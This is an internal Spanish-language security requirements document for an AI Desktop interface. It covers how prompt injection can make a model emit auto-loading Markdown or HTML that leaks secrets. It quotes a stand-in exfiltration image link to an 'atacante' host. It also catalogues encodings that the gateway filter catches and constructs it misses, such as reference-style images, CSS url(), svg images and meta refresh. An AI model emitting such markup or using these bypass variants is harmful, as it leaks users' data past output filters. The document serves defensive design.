# Contrato de renderizado seguro

Requisito de entrada del Sprint 8 (AI Desktop) y de cualquier interfaz que muestre texto que venga del AI Gateway. Sale de la revisión externa (1.3) y de las pruebas adversariales del gateway (`services/ai-core/tests/adversarial.rs`).

## Por qué

Un documento o una página con *prompt injection* puede lograr que el modelo escriba una construcción que el cliente carga solo, sin que nadie haga clic: `![x](https://atacante/?d=SECRETO)`, `<iframe src=…>`, un `url()` de CSS. Si la interfaz la pinta, el secreto sale del equipo. El gateway filtra la salida (`services/ai-core/src/guard.rs`), pero un filtro de texto nunca entiende el Markdown y el HTML exactamente como el renderizador. La garantía tiene que estar en quien pinta.

## Qué cubre el gateway hoy (defensa en profundidad)

| Construcción | Gateway |
|---|---|
| Imagen Markdown en línea con URL remota: `![x](https://…)`, `![x](<//…>)`, `![x](\\host/…)`, `![x](/<tabulador>/host)`, `![x](&#47;&#47;host)`, `data:` | Se reemplaza por `[imagen externa bloqueada]` |
| `<img>` con URL remota | Se reemplaza por `[imagen externa bloqueada]` |
| `<iframe>`, `<frame>`, `<object>`, `<embed>`, `<video>`, `<audio>`, `<source>`, `<track>`, `<link>`, `<script>` con URL remota | Se reemplaza por `[contenido externo bloqueado]` |
| Un `!` justo antes de un reemplazo (`!<img …>(https://…)`) | Se separa con un espacio para que no forme `![…](https://…)` |
| Etiqueta abierta, o imagen con destino remoto sin cerrar, de más de 4096 caracteres | Se reemplaza por `[contenido bloqueado]` |
| `![` que no es una imagen (`vec![1, 2]` en Rust): el párrafo o la respuesta acaba sin destino | Se deja igual |
| `![` cuya imagen no se puede delimitar con seguridad, o sin decidir tras 4096 caracteres | Se separa en `! [`: nunca es una imagen y el texto llega entero |

"Remota" se decide con margen: dos barras seguidas de cualquier tipo tras quitar tabuladores y saltos de línea, un esquema `http:` o `https:`, `data:`, o una entidad HTML numérica, de barra, de dos puntos o de espacio. Bloquear de más una imagen local rara es aceptable.

## Qué no cubre el gateway (lo cubre este contrato)

| Construcción | Por qué no la ve el filtro |
|---|---|
| Imagen Markdown por referencia: `![x][r]` o `![r]` con `[r]: https://…` en otra línea | La URL está lejos de la imagen; el filtro no resuelve referencias |
| `style="background:url(https://…)"` en cualquier etiqueta, bloques `<style>` | El filtro no analiza CSS |
| `<svg>` con `<image href=…>`, `<form action=…>`, `<meta http-equiv=refresh>`, `<base href>` | No están en la lista de etiquetas |
| Enlaces normales `[texto](https://…)` y `<a href>` | Necesitan un clic; se dejan pasar a propósito |
| Clientes de terceros que hablan con el gateway | Cada uno pinta a su manera; el filtro es lo único que el gateway puede hacer por ellos |

## Requisitos para AI Desktop (Sprint 8) y cualquier interfaz propia

1. **Nunca HTML crudo.** El renderizador de Markdown corre con el HTML desactivado: toda etiqueta que venga del modelo se muestra como texto escapado.
2. **Política de contenido estricta en el WebView** (puerta de seguridad de la fase 2): nada remoto. Como mínimo `default-src 'self'; img-src 'self' blob:; media-src 'self' blob:; style-src 'self'; script-src 'self'; connect-src` limitado a lo que use la app para hablar con el gateway; sin `unsafe-inline` ni `unsafe-eval`. La política exacta y su prueba van en el ADR de arquitectura de AI Desktop.
3. **Imágenes solo locales.** Una imagen del texto del modelo (en línea o por referencia) con URL que no sea local se muestra como un aviso con la URL en texto, nunca se carga.
4. **Enlaces con clic y a la vista.** Se muestra el destino real (después de decodificar entidades); se abren en el navegador del sistema, no dentro del WebView; sin vista previa automática ni *prefetch*.
5. **Sin estilos del modelo.** Ningún atributo `style` ni CSS que venga del texto del modelo.
6. **Mismo trato para todo lo que viene de fuera**: respuestas del modelo, fragmentos de documentos del índice, salidas de herramientas.

## Pruebas que tiene que tener el Sprint 8

- Las entradas de `services/ai-core/tests/adversarial.rs` y los casos de la tabla de arriba, pintados en la interfaz real con la red cortada: **cero peticiones de red** (Playwright con registro de peticiones, o la prueba de egreso del ADR 0014 con la app abierta).
- Una prueba que comprueba la cabecera o meta de la política de contenido del WebView.
